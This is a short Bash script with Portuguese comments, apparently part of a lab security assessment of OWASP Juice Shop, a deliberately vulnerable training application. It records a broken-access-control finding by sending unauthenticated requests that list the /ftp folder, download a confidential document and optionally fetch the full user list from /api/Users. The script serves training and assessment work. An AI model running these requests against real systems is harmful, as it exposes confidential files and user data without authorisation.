#!/usr/bin/env bash
# JS-02: exposicao de arquivo confidencial / controle de acesso quebrado no
# Juice Shop (OWASP A01/A05). A pasta /ftp serve arquivos que deveriam ser
# internos; acquisitions.md eh um documento confidencial baixavel direto,
# sem login. Desafio "Confidential Document" (1 estrela) -> por regra do
# enunciado, este eh o UNICO achado de 1 estrela permitido (JS-01 eh 2).
#
# Candidato opcional mais forte (descomente pra testar e, se funcionar,
# troque este achado por ele no relatorio, de categoria A01):
#   - listar todos os usuarios: GET /api/Users
#   - secao de administracao: abrir /#/administration no navegador
source "$(dirname "${BASH_SOURCE[0]}")/lib.sh"
exige_alvo "$JUICE" "Juice Shop"
inicia_evidencia "juice_02_broken_access.txt"

log "# 1) a pasta /ftp lista arquivos que deveriam ser internos"
req "listagem de /ftp" -X GET "$JUICE/ftp"

log ""
log "# 2) download direto do documento confidencial, sem autenticacao"
req "baixa /ftp/acquisitions.md" -X GET "$JUICE/ftp/acquisitions.md"

log ""
log "# 3) (candidato A01, opcional) lista de usuarios exposta"
req "GET /api/Users" -X GET "$JUICE/api/Users"

echo
echo ">>> Esperado: passo 2 baixa o conteudo do documento confidencial (200)."
echo "    Confira no passo 3 se /api/Users devolve a lista completa; se sim,"
echo "    use-o como achado A01 mais forte. Evidencia em $ARQ_EVID"
